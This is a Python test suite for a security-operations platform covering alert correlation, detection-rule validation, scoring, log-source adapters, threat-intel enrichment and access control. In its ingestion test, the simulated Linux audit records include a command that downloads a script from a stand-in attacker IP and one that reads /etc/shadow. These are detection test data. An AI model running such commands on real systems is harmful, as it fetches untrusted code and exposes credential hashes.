"""Comprehensive test suite for AEGIS v2.0 SOC workbench, research lab, integrations, and RBAC."""

from __future__ import annotations

import json
from pathlib import Path

import pytest
from werkzeug.security import generate_password_hash

from aegis.correlate.engine import CorrelationEngine
from aegis.correlate.scoring import IncidentScorer
from aegis.eval.experiments import load_experiment_dataset, run_correlation_experiment
from aegis.eval.health import evaluate_rule_diagnostics, validate_sigma_yaml
from aegis.eval.simulator import grade_simulator_submission, launch_simulator_scenario
from aegis.graph.builder import AttackGraphBuilder
from aegis.ingest.adapters import (
    format_jira_issue,
    format_revenant_envelope,
    format_servicenow_incident,
    format_vantage_envelope,
    normalize_multi_source,
)
from aegis.storage.postgres import POSTGRES_DDL, validate_postgres_dsn
from aegis.web.app import create_app

REPO_ROOT = Path(__file__).resolve().parent.parent


@pytest.fixture
def client(tmp_path):
    app = create_app(
        repo_root=REPO_ROOT,
        test_config={
            "TESTING": True,
            "AEGIS_DB": tmp_path / "platform.sqlite3",
            "AEGIS_LOG_DIR": tmp_path,
        },
    )
    with app.test_client() as test_client:
        yield test_client


def _seed_benchmark_case(client) -> str:
    resp = client.post(
        "/api/correlate",
        json={"dataset_preset": "benchmark", "window_minutes": 30, "gap_minutes": 10},
    )
    assert resp.status_code == 200
    data = resp.get_json()
    assert data["incident_count"] >= 1
    return str(data["incidents"][0]["incident_id"])


def test_phase1_case_workflow_reports_notifications_and_root_trace(client):
    cid = _seed_benchmark_case(client)

    # Case workflow update & notification generation
    wf_resp = client.post(
        f"/api/v1/cases/{cid}/status",
        json={
            "status": "investigating",
            "assigned_analyst": "tier1-triage",
            "resolution_reason": "Verifying outbound pivot",
            "workspace": "threat-hunt",
        },
    )
    assert wf_resp.status_code == 200
    wf = wf_resp.get_json()["workflow"]
    assert wf["status"] == "investigating"
    assert wf["assigned_analyst"] == "tier1-triage"
    assert wf["workspace"] == "threat-hunt"

    # Root cause trace endpoint
    trace_resp = client.post(f"/api/v1/cases/{cid}/trace", json={})
    assert trace_resp.status_code == 200
    trace = trace_resp.get_json()["trace"]
    assert trace["root_nodes"]
    assert trace["path_nodes"]

    # Investigation HTML and binary PDF reports
    html_report = client.get(f"/api/v1/cases/{cid}/report?format=html")
    assert html_report.status_code == 200
    assert "AEGIS Security Investigation Report" in html_report.get_data(as_text=True)

    pdf_report = client.get(f"/api/v1/cases/{cid}/report?format=pdf")
    assert pdf_report.status_code == 200
    pdf_bytes = pdf_report.get_data()
    assert pdf_bytes.startswith(b"%PDF-1.4")
    assert b"%%EOF" in pdf_bytes

    # Notifications + mark read + workbench pages
    notifs = client.get("/api/v1/notifications").get_json()
    assert notifs["unread"] >= 1
    assert client.post("/api/v1/notifications/read", json={}).status_code == 200
    assert client.get("/investigations/queue?status=investigating").status_code == 200
    assert client.get("/investigations/alerts?host=LAB").status_code == 200
    assert client.get("/investigations/reports").status_code == 200
    assert client.get("/api/v1/dashboard/summary").status_code == 200


def test_phase2_detection_engineering_studio_health_and_feedback(client):
    # Feedback recording
    fb_resp = client.post(
        "/api/v1/alerts/test-alert-1/feedback",
        json={
            "case_id": "case-1",
            "rule_id": "8a3f2b1e-4c5d-4e6f-9a7b-1c2d3e4f5a6b",
            "classification": "false_positive",
            "tuning_decision": "Exclude signed AV updater",
        },
    )
    assert fb_resp.status_code == 201

    # Sigma YAML validation, versioning & historical replay
    draft = """title: Test Custom Rule
id: 11111111-2222-4333-8444-555555555555
status: experimental
description: Validates mshta execution
tags:
  - attack.execution
  - attack.t1218.005
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\mshta.exe'
  condition: selection
level: high
"""
    val = client.post("/api/v1/rules/validate", json={"yaml": draft}).get_json()
    assert val["valid"] is True

    ver_resp = client.post(
        "/api/v1/rules/versions",
        json={"yaml": draft, "comment": "Initial custom rule", "rel_path": "custom/test.yml"},
    )
    assert ver_resp.status_code == 201
    assert ver_resp.get_json()["version"]["version_number"] == 1

    vers = client.get("/api/v1/rules/11111111-2222-4333-8444-555555555555/versions").get_json()["versions"]
    assert len(vers) == 1

    replay_resp = client.post(
        "/api/v1/rules/replay",
        json={"yaml": draft, "dataset": "full_attack_chain"},
    )
    assert replay_resp.status_code == 200
    assert replay_resp.get_json()["report"]["matched_count"] >= 1

    # Pages & diagnostics
    assert client.get("/detection/coverage").status_code == 200
    assert client.get("/detection/health").status_code == 200
    diag = evaluate_rule_diagnostics(REPO_ROOT)
    assert diag["summary"]["total_rules"] >= 13
    assert validate_sigma_yaml("invalid: [")["valid"] is False


def test_phase3_explainable_scoring_experiments_and_simulator(client):
    # Explainable scoring
    incidents = CorrelationEngine().process_from_file(REPO_ROOT / "tests/fixtures/malicious/full_attack_chain.json")
    assert incidents
    explanation = IncidentScorer().explain(incidents[0])
    assert explanation["score_100"] > 0
    assert len(explanation["factors"]) == 4
    total_pts = sum(f["points"] for f in explanation["factors"])
    assert abs(total_pts - explanation["score_100"]) <= 0.5

    # Correlation Experimentation Laboratory (5 strategies)
    name, alerts, creations, gt = load_experiment_dataset(REPO_ROOT, "benchmark_v1")
    report = run_correlation_experiment(dataset_name=name, alerts=alerts, creations=creations, ground_truth_groups=gt)
    strategy_names = [s["strategy"] for s in report["strategies"]]
    assert strategy_names == ["time_based", "entity_based", "process_lineage", "graph_based", "combined_aegis"]
    aegis_row = next(s for s in report["strategies"] if s["strategy"] == "combined_aegis")
    assert aegis_row["false_merges"] == 0
    assert aegis_row["peak_memory_kb"] >= 0

    exp_api = client.post(
        "/api/v1/experiments/run",
        json={"dataset_preset": "mixed", "window_minutes": 30, "gap_minutes": 10},
    )
    assert exp_api.status_code == 200
    assert len(exp_api.get_json()["report"]["strategies"]) == 5

    # Analyst Investigation Simulator
    pkg = launch_simulator_scenario(REPO_ROOT, "sim-process-tree", mode="aegis_graph")
    assert pkg["total_events"] == 3 and pkg["bundles"]

    start_resp = client.post("/api/v1/simulator/start", json={"scenario_id": "sim-process-tree", "mode": "manual_query"})
    assert start_resp.status_code == 200
    assert start_resp.get_json()["bundles"] == []

    for mode, secs in (("manual_query", 85.0), ("aegis_graph", 18.0)):
        sub = client.post(
            "/api/v1/simulator/submit",
            json={
                "scenario_id": "sim-process-tree",
                "mode": mode,
                "participant": "analyst_x",
                "root_process": "job.exe",
                "affected_hosts": ["LAB-01"],
                "primary_technique": "T1003.001",
                "verdict": "true_incident",
                "root_seconds": secs * 0.6,
                "total_seconds": secs,
            },
        )
        assert sub.status_code == 201
        assert sub.get_json()["grade"]["accuracy"] == 1.0

    # Verify TTT speedup summary was computed from the paired attempts
    assert sub.get_json()["ttt_summary"]["paired_count"] == 1
    assert client.get("/research/datasets").status_code == 200
    assert client.get("/research/experiments").status_code == 200
    assert client.get("/research/simulator").status_code == 200

    # Ensure wrong answers reduce score proportionally
    partial = grade_simulator_submission(
        scenario_id="sim-process-tree",
        mode="manual_query",
        participant="p2",
        root_process="wrong.exe",
        affected_hosts=["LAB-01"],
        primary_technique="T1003.001",
        verdict="true_incident",
        root_seconds=10.0,
        total_seconds=15.0,
    )
    assert partial["accuracy"] == pytest.approx(0.6)


def test_phase4_multi_source_adapters_intel_and_ticketing(client):
    # Multi-source normalization + live ingestion
    auditd_records = [
        {"type": "EXECVE", "timestamp": "2026-12-01T10:00:00Z", "hostname": "lnx-01", "username": "app", "exe": "/usr/bin/curl", "proctitle": "curl http://198.51.100.42/s.sh", "pid": 100, "ppid": 90},
        {"type": "SYSCALL", "timestamp": "2026-12-01T10:00:10Z", "hostname": "lnx-01", "username": "app", "exe": "/bin/cat", "proctitle": "cat /etc/shadow", "pid": 101, "ppid": 100},
    ]
    zeek_records = [
        {"ts": 1764583200, "uid": "Cz1", "id.orig_h": "10.0.1.5", "id.resp_h": "198.51.100.42", "id.resp_p": 445, "proto": "smb"}
    ]
    suri_records = [
        {"timestamp": "2026-12-01T10:01:00Z", "src_ip": "10.0.1.5", "dest_ip": "198.51.100.42", "alert": {"signature_id": 1, "signature": "Cobalt Strike Beacon", "category": "Trojan", "severity": 1}}
    ]
    assert normalize_multi_source("linux_auditd", auditd_records)[0][1]["mitre_technique"] == "T1003.008"
    assert normalize_multi_source("zeek", zeek_records)[0][0]["mitre_technique"] == "T1021.002"
    assert normalize_multi_source("suricata", suri_records)[0][0]["severity"] == "critical"

    ing = client.post("/api/v1/integrations/ingest", json={"source_type": "linux_auditd", "records": auditd_records})
    assert ing.status_code == 201
    assert ing.get_json()["incident_count"] >= 1

    # Add IOC & enrich cases
    ioc_resp = client.post(
        "/api/v1/integrations/intel",
        json={"indicator": "198.51.100.42", "ioc_type": "ip", "threat_level": "critical", "description": "Lab C2"},
    )
    assert ioc_resp.status_code == 201
    enrich = client.post("/api/v1/integrations/intel/enrich", json={})
    assert enrich.status_code == 200
    assert enrich.get_json()["matches"] >= 1

    # Ticket / VANTAGE / REVENANT formatters & UI pages
    case = client.get("/api/v1/cases").get_json()["incidents"][0]
    assert format_jira_issue(case)["schema"] == "jira.issue.v3"
    assert format_servicenow_incident(case)["schema"] == "servicenow.incident.v1"
    assert format_vantage_envelope(case)["schema"] == "vantage.aegis.adapter.v1"
    assert format_revenant_envelope(case)["schema"] == "revenant.aegis.adapter.v1"

    assert client.get("/integrations/sources").status_code == 200
    assert client.get("/integrations/intel").status_code == 200
    assert client.get("/integrations/webhooks").status_code == 200
    assert client.get("/response/history").status_code == 200


def test_phase5_rbac_workspaces_postgres_retention_and_backup(client, tmp_path):
    # Admin user/workspace/settings/backup operations
    ws = client.post("/api/v1/admin/workspaces", json={"name": "red-team", "description": "Adversary emulation"})
    assert ws.status_code == 201

    cfg = client.post(
        "/api/v1/admin/settings",
        json={"storage_backend": "postgresql", "postgres_dsn": "postgresql://aegis:pass@db:5432/aegis", "retention_days": 60},
    )
    assert cfg.status_code == 200
    assert validate_postgres_dsn("postgresql://aegis:pass@db:5432/aegis")["port"] == "5432"
    assert "CREATE TABLE IF NOT EXISTS case_workflows" in POSTGRES_DDL

    ret = client.post("/api/v1/admin/retention", json={"dry_run": True, "days": 30})
    assert ret.status_code == 200

    backup = client.get("/api/v1/admin/backup").get_json()
    assert backup["schema_version"] == 1
    restore = client.post("/api/v1/admin/restore", json={"backup": backup})
    assert restore.status_code == 200

    assert client.get("/admin/users").status_code == 200
    assert client.get("/admin/settings").status_code == 200
    assert client.get("/admin/audit").status_code == 200

    # Verify RBAC enforcement with AEGIS_USERS_FILE multi-user auth
    users_file = tmp_path / "users.json"
    users_file.write_text(json.dumps({
        "admin_user": generate_password_hash("pw1"),
        "viewer_user": generate_password_hash("pw2"),
    }))
    rbac_app = create_app(
        repo_root=REPO_ROOT,
        test_config={
            "TESTING": True,
            "AEGIS_DB": tmp_path / "rbac.sqlite3",
            "AEGIS_LOG_DIR": tmp_path,
            "AEGIS_USERS_FILE": str(users_file),
        },
    )
    rbac_app.config["PLATFORM_STORE"].upsert_user(username="admin_user", role="admin")
    rbac_app.config["PLATFORM_STORE"].upsert_user(username="viewer_user", role="viewer")

    rc = rbac_app.test_client()
    # Viewer can read dashboard & cases
    assert rc.get("/api/v1/cases", auth=("viewer_user", "pw2")).status_code == 200
    # Viewer is blocked from mutating case workflow or running live/dry-run playbooks
    assert rc.post("/api/v1/cases/fake/status", json={"status": "closed"}, auth=("viewer_user", "pw2")).status_code == 403
    assert rc.post("/api/playbooks/run", json={"filename": "credential_theft.yml", "dry_run": True}, auth=("viewer_user", "pw2")).status_code == 403
    # Admin is allowed to manage users
    assert rc.post("/api/v1/admin/users", json={"username": "tier2", "role": "lead_analyst"}, auth=("admin_user", "pw1")).status_code == 201


def test_graph_builder_root_trace_helper():
    incidents = CorrelationEngine().process_from_file(REPO_ROOT / "tests/fixtures/malicious/full_attack_chain.json")
    builder = AttackGraphBuilder()
    graph = builder.build(incidents[0])
    timeline = builder.build_timeline(incidents[0])
    trace = AttackGraphBuilder.trace_root_cause(graph, timeline)
    assert trace["root_nodes"]
    assert trace["path_nodes"]
